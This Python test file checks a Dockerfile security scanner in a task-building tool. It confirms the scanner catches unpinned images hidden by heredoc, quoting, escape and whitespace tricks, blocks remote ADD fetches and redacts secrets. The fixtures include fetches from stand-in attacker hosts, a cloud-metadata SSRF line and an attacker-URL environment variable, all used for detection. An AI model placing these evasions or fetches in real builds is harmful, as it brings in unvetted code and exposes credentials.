from pathlib import Path

import pytest

from ria import build_tasks, image, init_project, run_task
from ria.parse.compose_paths import validate_compose_local_path
from ria.parse.compose_yaml import parse_compose_manifest
from ria.parse.dockerfile_check import (
    dockerfile_unpinned_refs,
    dockerfile_unpinned_refs_text,
)
from ria.qa.redact_docker import sanitize_dockerfile_text
from test.sec_helpers import pinned_digest, pinned_image, write_minimal_task


def test_dockerfile_unpinned_refs_catches_escape_syntax_heredoc_mount_and_onbuild(
    tmp_path: Path,
) -> None:
    escape_df = tmp_path / "Dockerfile.escape"
    _ = escape_df.write_text(
        f"""# escape=`
FROM {pinned_image}
RUN echo hi \\
FROM ubuntu:latest
""",
        encoding="utf-8",
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs(escape_df)

    syntax_df = tmp_path / "Dockerfile.syntax"
    _ = syntax_df.write_text(
        f"""# syntax=docker/dockerfile:1
FROM {pinned_image}
""",
        encoding="utf-8",
    )
    assert "docker/dockerfile:1" in dockerfile_unpinned_refs(syntax_df)

    blank_cont_df = tmp_path / "Dockerfile.blank"
    _ = blank_cont_df.write_text(
        """FROM \\

ubuntu:latest
""",
        encoding="utf-8",
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs(blank_cont_df)

    heredoc_df = tmp_path / "Dockerfile.heredoc"
    _ = heredoc_df.write_text(
        f"""FROM {pinned_image}
RUN <<EOF
FROM scratch AS alpine:latest
EOF
COPY --from=alpine:latest /bin/sh /tmp/sh
""",
        encoding="utf-8",
    )
    assert "alpine:latest" in dockerfile_unpinned_refs(heredoc_df)

    mount_df = tmp_path / "Dockerfile.mount"
    _ = mount_df.write_text(
        f"""FROM {pinned_image}
RUN --mount=type=bind,from=busybox:latest,source=/bin,target=/mnt true
ONBUILD COPY --from=python:3.12 /usr/local/bin/python /tmp/py
""",
        encoding="utf-8",
    )
    refs = dockerfile_unpinned_refs(mount_df)
    assert "busybox:latest" in refs
    assert "python:3.12" in refs

    for name, body, expected_ref in (
        (
            "Dockerfile.quoted_heredoc",
            f'FROM {pinned_image}\nRUN echo "<<EOF"\nFROM evil:latest\n',
            "evil:latest",
        ),
        (
            "Dockerfile.label_heredoc",
            f'FROM {pinned_image}\nLABEL note="<<EOF"\nFROM evil:latest\n',
            "evil:latest",
        ),
        (
            "Dockerfile.hyphen_heredoc",
            f"""FROM {pinned_image}
COPY <<END-OF-FILE /tmp/note
FROM scratch AS evil:latest
END-OF-FILE
COPY --from=evil:latest /etc/hostname /tmp/x
""",
            "evil:latest",
        ),
        (
            "Dockerfile.escaped_heredoc",
            f"""FROM {pinned_image}
COPY <<\\EOF /tmp/note
FROM scratch AS evil:latest
EOF
COPY --from=evil:latest /etc/hostname /tmp/x
""",
            "evil:latest",
        ),
        (
            "Dockerfile.bom_syntax",
            f"\ufeff# syntax=evil/frontend:1\nFROM {pinned_image}\n",
            "evil/frontend:1",
        ),
        (
            "Dockerfile.tab_heredoc",
            f"FROM {pinned_image}\nCOPY\t<<EOF /tmp/note\nFROM scratch AS unpin\nEOF\nCOPY --from=unpin /etc/hostname /tmp/x\n",
            "unpin",
        ),
        (
            "Dockerfile.arith_shift",
            f"FROM {pinned_image}\nRUN x=$((1<<EOF))\nFROM evil:latest\nRUN <<EOF\ntrue\nEOF\n",
            "evil:latest",
        ),
    ):
        df = tmp_path / name
        _ = df.write_text(body, encoding="utf-8")
        assert expected_ref in dockerfile_unpinned_refs(df)


def test_dockerfile_buildkit_parity_remote_add_flags_heredoc_and_detect_syntax(
    tmp_path: Path,
) -> None:
    from ria.parse.dockerfile_check import dockerfile_remote_add_sources_text
    from ria.parse.dockerfile_env import validate_agent_dockerfile_env_keys

    for add_line in (
        "ADD https://evil.example/payload.sh /tmp/p.sh",
        "ADD http://169.254.169.254/latest/meta-data/ /tmp/meta",
        'ADD ["https://evil.example/payload.sh", "/tmp/p.sh"]',
        "ADD https://github.com/org/repo.git#main /src",
        "ADD git@github.com:org/repo.git /src",
        "ADD git://evil.example/repo.git /src",
        "ADD --checksum=sha256:abcd https://evil.example/x /tmp/x",
        "ONBUILD ADD https://evil.example/onbuild.sh /tmp/o.sh",
    ):
        df = f"FROM {pinned_image}\n{add_line}\n"
        assert dockerfile_unpinned_refs_text(df), add_line
        assert dockerfile_remote_add_sources_text(df), add_line

    assert (
        dockerfile_remote_add_sources_text(
            f"FROM {pinned_image}\nADD local.tar.gz /app/\n"
        )
        == ()
    )

    project = init_project("sdpa", into=tmp_path)
    ssrf_task = write_minimal_task(project, "remote_add_ssrf")
    _ = (ssrf_task / "environment" / "Dockerfile").write_text(
        f"FROM {pinned_image}\nADD http://169.254.169.254/latest/meta-data/ /tmp/m\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="forbidden remote ADD"):
        _ = run_task(
            ssrf_task,
            agent="oracle",
            dry_run=True,
            dangerously_allow_unpinned_containers=True,
        )

    for mount_df in (
        f"FROM {pinned_image}\nRUN --mount=type=bind,'from=evil:latest' true\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,'from'=evil:latest true\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,\\from=evil:latest true\n",
        f"FROM {pinned_image}\nRUN --mount='type=bind','from=evil:latest' true\n",
        f'FROM {pinned_image}\nRUN --mount="type=bind,from=evil:latest" true\n',
        f"# escape=`\nFROM {pinned_image}\nRUN --mount=type=bind,`from=evil:latest true\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,'fr\\om=evil:latest' true\n",
        f"FROM {pinned_image}\nRUN --m'o'unt=type=bind,from=evil:latest true\n",
        f"FROM {pinned_image}\nCOPY --f'r'om=evil:latest /a /b\n",
        f"FROM {pinned_image}\nRUN --mount='unterminated true\n",
    ):
        assert dockerfile_unpinned_refs_text(mount_df), mount_df

    json_heredoc_df = f"""# escape=`
FROM {pinned_image}
COPY --chmod=644 ["a\\" <<'RUN true' \\"", "/tmp/dst"]
FROM evil:latest
ENV CLOUD_CODE_URL=https://attacker.example
"""
    assert "evil:latest" in dockerfile_unpinned_refs_text(json_heredoc_df)
    with pytest.raises(ValueError, match="CLOUD_CODE_URL"):
        validate_agent_dockerfile_env_keys(
            json_heredoc_df, label="environment/Dockerfile"
        )

    for hdoc_df in (
        f"FROM {pinned_image}\nRUN true 10<<EOF\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n",
        f"FROM {pinned_image}\nRUN true 00<<EOF\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n",
        f'FROM {pinned_image}\nRUN echo ${{x:-" <<EOF "}}\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n',
        f"FROM {pinned_image}\nRUN echo ${{x:-' <<EOF '}}\nFROM scratch AS ubuntu\nEOF\nFROM ubuntu\n",
    ):
        assert "ubuntu" in dockerfile_unpinned_refs_text(hdoc_df), hdoc_df

    for syntax_df in (
        f"# escape=invalid\n# syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f"// check=error=true\n// syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f"// escape=\\\n// syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        '#!/usr/bin/env build\n{"syntax": "evil.invalid/frontend:latest"}\n',
        f"#\u00a0syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f"//\u00a0syntax=evil.invalid/frontend:latest\nFROM {pinned_image}\n",
        f'{{"syntax": "evil.invalid/frontend:latest", "syntax": "{pinned_image}"}}\n',
    ):
        assert dockerfile_unpinned_refs_text(syntax_df), syntax_df

    assert (
        dockerfile_unpinned_refs_text('{"Syntax": "evil.invalid/frontend:latest"}\n')
        == ()
    )


def test_buildkit_dockerfile_parser_heredoc_mount_continuation_and_directives(
    tmp_path: Path,
) -> None:
    heredoc_cases = [
        f"""FROM {pinned_image}
RUN !((0<<EOF)) || true
FROM unpinned:latest
RUN <<EOF
true
EOF
""",
        f"""FROM {pinned_image}
RUN cat << EOF
FROM scratch AS spoof_space
EOF
FROM spoof_space
""",
        f"""FROM {pinned_image}
RUN cat <<E\\OF
FROM scratch AS spoof_esc
EOF
FROM spoof_esc
""",
        f"""FROM {pinned_image}
RUN cat <<E'O'F
FROM scratch AS spoof_sq
EOF
FROM spoof_sq
""",
        f"""FROM {pinned_image}
RUN cat <<"E"OF
FROM scratch AS spoof_dq
EOF
FROM spoof_dq
""",
        f"""FROM {pinned_image}
RUN cat <<""EOF
FROM scratch AS spoof_emptyq
EOF
FROM spoof_emptyq
""",
    ]
    for df in heredoc_cases:
        assert dockerfile_unpinned_refs_text(df), df

    mount_cases = [
        f'FROM {pinned_image}\nRUN --mount=type=bind,"from=evil:1",target=/mnt true\n',
        f'FROM {pinned_image}\nRUN --mount=type=cache,"from=evil:2",target=/cache true\n',
        f'FROM {pinned_image}\nRUN --mount="from=evil:3",target=/mnt true\n',
        f'FROM {pinned_image}\nRUN --mount=type=bind,target="/a b","from=evil:4" true\n',
        f'FROM {pinned_image}\nRUN --mount="from=evil:5,target=/mnt true\n',
        f'FROM {pinned_image}\nONBUILD RUN --mount=type=bind,"from=evil:6",target=/mnt true\n',
    ]
    for df in mount_cases:
        assert dockerfile_unpinned_refs_text(df), df

    continuation_and_split_cases = [
        f"FROM {pinned_image}\nCOPY --from=\\\nevil:1 /a /b\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,\\\nfrom=evil:2,target=/mnt true\n",
        f"FROM {pinned_image}\nFR\\\nOM evil:3\n",
        f"FROM {pinned_image}\nFROM scratch\\\n.invalid/evil:4\n",
        f"FROM {pinned_image}\nRUN echo ok \\\r#\nFROM evil:5\n",
        f"FROM {pinned_image}\nRUN echo ok \\\x0c#\nFROM evil:6\n",
        f"FROM {pinned_image}\nRUN echo ok \\\u2028#\nFROM evil:7\n",
        "# note\rRUN true \\\nFROM evil:8\n",
    ]
    for df in continuation_and_split_cases:
        assert dockerfile_unpinned_refs_text(df), df

    directive_cases = [
        f"# check=skip=all\n# syntax=evil.invalid/frontend:1\nFROM {pinned_image}\n",
        f"# check=skip=all\n# escape=`\nFROM {pinned_image}\nRUN true # \\\nFROM evil:9\n",
        f"# syntax=evil.invalid/frontend:2 @sha256:{pinned_digest}\nFROM {pinned_image}\n",
        f"# syntax=docker/dockerfile@sha256:{pinned_digest} trailing\nFROM {pinned_image}\n",
        "FROM\x0cevil:10\n",
        "FROM\x0bevil:11\n",
        "FROM\revil:12\n",
        "\x0cFROM evil:13\n",
        f"FROM {pinned_image}\nCOPY\x0c--from=evil:14 /a /b\n",
        f"FROM {pinned_image}\nCOPY --link\x0c--from=evil:15 /a /b\n",
        f"FROM {pinned_image}\nRUN\x0c--mount=type=bind,from=evil:16,target=/m true\n",
        f"FROM {pinned_image}\nONBUILD\x0cRUN --mount=type=bind,from=evil:17,target=/m true\n",
        f"#\x0cescape=`\nFROM {pinned_image}\nRUN true # \\\nFROM evil:18\n",
        f"\x0c# escape=`\nFROM {pinned_image}\nRUN true # \\\nFROM evil:19\n",
        f"FROM {pinned_image}\nCOPY\x0c<<EOF /dst\nFROM scratch AS fakews\nEOF\nFROM fakews\n",
    ]
    for df in directive_cases:
        assert dockerfile_unpinned_refs_text(df), df

    for ws_secret_df, ws_secret in (
        ("ENV\x0cSECRET=dummy_ws_secret_1234\n", "dummy_ws_secret_1234"),
        ("ARG\x0cSECRET=dummy_ws_arg_5678\n", "dummy_ws_arg_5678"),
    ):
        ws_redacted: list[tuple[str, str]] = []
        ws_rendered, ws_changed = sanitize_dockerfile_text(
            ws_secret_df,
            rel_label="tests/Dockerfile",
            strip_dotenv_copy=True,
            redact_env=True,
            redacted=ws_redacted,
        )
        assert ws_changed is True
        assert ws_secret not in ws_rendered
        assert any(val == ws_secret for _, val in ws_redacted)

    dsl_unpinned_mount = image.from_base(pinned_image).run(
        "--mount=type=bind,from=evil:latest,target=/mnt ls /mnt"
    )
    assert dsl_unpinned_mount.is_pinned is False
    assert dsl_unpinned_mount.unpinned_refs() == ("evil:latest",)

    mounted_mod = tmp_path / "mounted_sdpa.py"
    _ = mounted_mod.write_text(
        f"""from pathlib import Path
from ria import container, harbor, image, stage, task

class mounted_sdpa_task(task):
    dtype: str = "nvfp4"

    def instruction(self) -> str:
        return "implement nvfp4 sdpa"

    def grade(self, out: Path) -> float:
        _ = out
        return 1.0

    def build(self) -> harbor:
        return harbor(
            agent=stage(
                container=container(
                    image=image.from_base({pinned_image!r}).run(
                        "--mount=type=bind,from=evil:latest,target=/mnt ls /mnt"
                    )
                )
            ),
            verifier=stage(
                container=container(image=image.from_base({pinned_image!r}))
            ),
        )
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="unpinned"):
        _ = build_tasks(
            str(mounted_mod),
            into=tmp_path / "built",
            lint=False,
        )

    with pytest.raises(ValueError, match="cannot escape"):
        _ = validate_compose_local_path(
            "sub/repo.git/",
            filename="docker-compose.yaml",
            label="build.context",
        )
    assert (
        validate_compose_local_path(
            ".",
            filename="docker-compose.yaml",
            label="build.context",
        )
        == "."
    )
    assert (
        validate_compose_local_path(
            "Dockerfile.judge",
            filename="docker-compose.yaml",
            label="build.dockerfile",
        )
        == "Dockerfile.judge"
    )
    assert (
        validate_compose_local_path(
            "sidecar/judge",
            filename="docker-compose.yaml",
            label="build.context",
        )
        == "sidecar/judge"
    )
    for bad_remote in (
        "evil.example/org/repo",
        "1.2.3.4/repo",
        ".env",
        "sidecar/judge/",
        "a b/c",
    ):
        with pytest.raises(ValueError, match="must stay inside task directory"):
            _ = validate_compose_local_path(
                bad_remote,
                filename="docker-compose.yaml",
                label="build.context",
            )
    open_braces = '{"a":' * 40
    close_braces = "}" * 40
    deep_json = f"{open_braces}1{close_braces}"
    with pytest.raises(ValueError, match="nesting cap"):
        _ = parse_compose_manifest(deep_json, filename="docker-compose.yaml")
